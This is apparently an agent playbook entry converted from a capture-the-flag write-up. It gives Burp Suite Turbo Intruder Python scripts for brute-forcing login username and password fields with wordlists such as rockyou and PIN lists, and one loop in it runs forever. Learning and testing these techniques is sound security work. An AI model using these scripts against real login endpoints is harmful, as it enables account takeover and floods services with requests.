---
id: challenge-turbo-intruder-in-burp-suite-a342a3
name: turbo intruder in burp suite
description: Set “%s” to the parameter for brute force. For example, set %s as the value of password then we can brute force to password. Here is the Python cheat sheet. We can use either code depending on the situation.
category: pwn
triggers: [turbo intruder in burp suite, general, unknown, turbo, intruder, burp, suite]
tools: [python]
artifacts: [.txt]
requires: [attachment]
auto: false
trusted: false
priority: 30
network: false
validation: imported
source_playbook: jesusgavancho-exploit-notes-7f3068678dad
source_type: challenge
version: 1.0.0
level: technique
depends_on: [pwn-category-overview]
references: [skill:pwn-category-overview]
created_at: 2026-12-20
updated_at: 2026-12-20
evaluation_status: unverified
---
# turbo intruder in burp suite

> Converted from a challenge write-up. **Reference only:** this is
> challenge-specific evidence, not a reusable technique. Keep
> `auto: false` and `trusted: false` unless a generic technique is
> extracted and separately tested.

**Source:** `jesusgavancho-exploit-notes-7f3068678dad.json` (`TECH-2AC0AEA96D0B265A`)
**Source validation:** `imported`

## When to use

- turbo intruder in burp suite
- general
- Unknown

## Steps

### 1. Using Single Parameter

Set “%s” to the parameter for brute force. For example, set %s as the value of password then we can brute force to password. Here is the Python cheat sheet. We can use either code depending on the situation. Documented artifact: POST /login HTTP/1.1 ... username=admin&password=%s

### 2. Using Single Parameter (command 2)

Set “%s” to the parameter for brute force. For example, set %s as the value of password then we can brute force to password. Here is the Python cheat sheet. We can use either code depending on the situation.

```python
def queueRequests(target, wordlists):
    engine = RequestEngine(endpoint=target.endpoint,
                        concurrentConnections=5,
                        requestsPerConnection=5,
                        pipeline=False
                        )

    # Brute force (wordlist)
    for word in open('/usr/share/wordlists/rockyou.txt'):
        engine.queue(target.req, word.rstrip())

    # Brute force (0 - 255)
    for i in range(0, 255):
        engine.queue(target.req, str(i))

    # Brute force (0000 - 9999)
    for word in open('/usr/share/seclists/Fuzzing/4-digits-0000-9999.txt'):
        engine.queue(target.req, word.rstrip())

    # Brute Force (alphabet)
    for word in open('/usr/share/seclists/Fuzzing/char.txt'):
        engine.queue(target.req, word.rstrip())

    # Brute Force (alphanum upper-lower)
    for word in open('/usr/share/seclists/Fuzzing/alphanum-case.txt'):
        engine.queue(target.req, word.rstrip())

    # Null payloads (infinite loop)
    i = 0
    while i < 1:
        engine.queue(target.req, None)

    # Null payloads (100 loops)
    i = 0
    while i < 100:
        engine.queue(target.req, None)
        i += 1

def handleResponse(req, interesting):
    if interesting:
        table.add(req)
```

### 3. Using Multiple Parameters

In addition to simple parameter, we can apply multiple parameters e.g. username and password. Here is the Python script. We need to apply multiple words for each parameter as below. Documented artifact: POST /login HTTP/1.1 ... username=%s&password=%s

### 4. Using Multiple Parameters (command 2)

In addition to simple parameter, we can apply multiple parameters e.g. username and password. Here is the Python script. We need to apply multiple words for each parameter as below.

```python
def queueRequests(target, wordlists):
    engine = RequestEngine(endpoint=target.endpoint,
                        concurrentConnections=5,
                        requestsPerConnection=100,
                        pipeline=False)

    # Set multiple words for parameters.
    for word1 in open('/path/to/usernames'):
        for word2 in open('/path/to/passwords'):
            engine.queue(target.req, [word1.rstrip(), word2.rstrip()])

def handleResponse(req, interesting):
    # currently available attributes are req.status, req.wordcount, req.length and req.response
    if req.status != 404:
        table.add(req)
```

## Review checklist

- Replace challenge-specific paths, hostnames, hashes, and constants.
- Confirm the command works on a synthetic fixture.
- Set `auto: true` and `trusted: true` only after a successful test.
- Do not store live flags or credentials in this skill.
